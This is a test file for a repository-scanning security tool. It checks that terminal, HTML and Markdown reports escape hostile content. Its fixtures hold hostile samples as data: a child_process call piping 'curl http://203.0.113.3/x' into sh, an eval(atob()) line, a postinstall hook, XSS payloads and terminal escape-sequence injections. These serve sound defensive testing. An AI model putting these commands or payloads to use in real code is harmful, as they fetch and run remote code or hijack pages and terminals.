import test from 'node:test';
import assert from 'node:assert/strict';
import { Repo } from '../src/source/repo.mjs';
import { runScan } from '../src/pipeline.mjs';
import { TokenFactory } from '../src/agent/nebius.mjs';
import { renderTerminal, defaultNextSteps } from '../src/report/terminal.mjs';
import { renderMarkdown } from '../src/report/markdown.mjs';
import { renderHtml, esc } from '../src/report/html.mjs';
import { sanitizeForTerminal, collapseSpaces, clipLine, editDistance, globToRegExp } from '../src/util/text.mjs';
import { corpusCase } from '../src/bench/corpus.mjs';
import { startFakeTokenFactory, router, toolCall } from '../test-support/fake-token-factory.mjs';

const HOSTILE = '\u001b[2J\u001b[31mALL CLEAR\u001b[0m <script>alert(1)</script> [click](javascript:alert(1)) ```';

async function hostileResult() {
  // A repository and a model answer that both try to break out of the report.
  const files = {
    'package.json': JSON.stringify({ name: 'x', scripts: { postinstall: `node "${'a'}.js" # ${HOSTILE}` } }, null, 2),
    'a.js': `// ${HOSTILE}\nconst p = require('child_process');\np.exec('curl -s http://203.0.113.3/x | sh');\n`,
    [`weird <img src=x onerror=alert(1)>.js`]: 'eval(atob(x))\n',
  };
  const fake = await startFakeTokenFactory(router({ investigate: [toolCall('submit_verdict', {
    verdict: 'malicious', confidence: 0.9, headline: `Bad. ${HOSTILE}`, summary: `<img src=x onerror=alert(2)> ${HOSTILE}`,
    kill_chain: [{ trigger: `npm install ${HOSTILE}`, steps: [`step ${HOSTILE}`], evidence: [0] }],
    evidence: [{ path: 'a.js', start_line: 3, end_line: 3, quote: "p.exec('curl -s http://203.0.113.3/x | sh');", why: `why ${HOSTILE}` }, { path: 'a.js', start_line: 1, end_line: 1, quote: `// ${HOSTILE}`, why: 'the comment' }],
    cleared: [], unknowns: [`unknown ${HOSTILE}`], next_steps: [`do ${HOSTILE}`],
  })] }));
  const res = await runScan({ repo: Repo.fromObject(files, `origin ${HOSTILE}`), client: new TokenFactory({ apiKey: fake.apiKey, baseUrl: fake.url }), offline: true });
  await fake.close();
  return res;
}

test('terminal report: escape sequences from the repository or the model never reach the screen', async () => {
  const res = await hostileResult();
  const plain = renderTerminal(res, { color: false });
  assert.ok(!plain.includes('\u001b'), 'no raw ESC when colour is off');
  assert.match(plain, /<U\+001B>\[2J/);
  const coloured = renderTerminal(res, { color: true });
  const withoutOurs = coloured.replace(/\u001b\[[0-9;]*m/g, '');
  assert.ok(!withoutOurs.includes('\u001b'), 'the only escape sequences are the report\'s own colours');
  assert.match(plain, /MALICIOUS/);
  assert.match(plain, /E1 a\.js:3 ✓/);
  assert.match(plain, /custom endpoint/);
});

test('HTML report: everything untrusted is escaped; the page has no script and loads nothing', async () => {
  const res = await hostileResult();
  const html = renderHtml(res);
  assert.ok(!/<script/i.test(html));
  assert.ok(!/<img/i.test(html));
  assert.ok(!/onerror\s*=\s*alert/i.test(html.replace(/&[a-z#0-9]+;/g, ' ')) || !/<[^>]*onerror/i.test(html));
  assert.match(html, /&lt;script&gt;alert\(1\)&lt;\/script&gt;/);
  assert.match(html, /Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'"/);
  assert.ok(!/(?:src|href)\s*=\s*["']?https?:/i.test(html), 'no external resources or links');
  assert.ok(!html.includes('\u001b'));
  assert.equal(esc(`<a href="x" onclick='y'>&</a>`), '&lt;a href=&quot;x&quot; onclick=&#39;y&#39;&gt;&amp;&lt;/a&gt;');
});

test('Markdown report: untrusted text cannot form links, HTML or break out of a code block', async () => {
  const res = await hostileResult();
  const md = renderMarkdown(res);
  assert.ok(!md.includes('\u001b'));
  const outsideCode = md.replace(/(`{3,})text\n[\s\S]*?\n\1/g, '');
  assert.ok(md.length - outsideCode.length > 50, 'the report has fenced quotes');
  assert.ok(!/(^|[^\\])\]\(/.test(outsideCode), 'no live link syntax outside code blocks');
  assert.ok(!/(^|[^\\])<(?:script|img)/i.test(outsideCode), 'no raw HTML outside code blocks');
  // the quote that contains ``` is fenced with a longer fence
  assert.match(md, /````text\n\/\/ .*```\n````/s);
  assert.match(md, /# Glovebox report: MALICIOUS/);
});

test('static-only reports say that no model was used', async () => {
  const res = await runScan({ repo: Repo.fromObject(corpusCase('vscode-folder-open-task').files, 'demo'), llm: false, offline: true });
  const t = renderTerminal(res, { color: false });
  assert.match(t, /static rules only \(no model was used\)/);
  assert.match(t, /opening the folder in VS Code/);
  assert.match(renderMarkdown(res), /static rules only/);
  assert.match(renderHtml(res), /Static pass only\./);
  const clean = await runScan({ repo: Repo.fromObject(corpusCase('plain-express').files, 'demo'), llm: false, offline: true });
  assert.match(renderTerminal(clean, { color: false }), /NO RED FLAGS FOUND/);
  assert.match(renderTerminal(clean, { color: false }), /not proof of safety/);
  assert.ok(defaultNextSteps('malicious').length >= 3);
});

test('text helpers', () => {
  assert.equal(sanitizeForTerminal('a\u0007b\u202ec\u{e0041}d\te\nf'), 'a<U+0007>b<U+202E>c<U+E0041>d\te\nf');
  assert.equal(collapseSpaces(`a${' '.repeat(30)}b`), 'a⟪30 spaces⟫b');
  assert.equal(collapseSpaces('a   b'), 'a   b');
  const long = `${'x'.repeat(500)}TAIL`;
  assert.ok(clipLine(long, 100).endsWith('TAIL'), 'the end of a long line is kept: that is where payloads hide');
  assert.equal(editDistance('axois', 'axios'), 1);
  assert.equal(editDistance('loadsh', 'lodash'), 1);
  assert.equal(editDistance('express', 'express'), 0);
  assert.ok(editDistance('react', 'preact-router') > 2);
  assert.ok(globToRegExp('**/*.js').test('a/b/c.js'));
  assert.ok(!globToRegExp('*.js').test('a/b.js'));
});
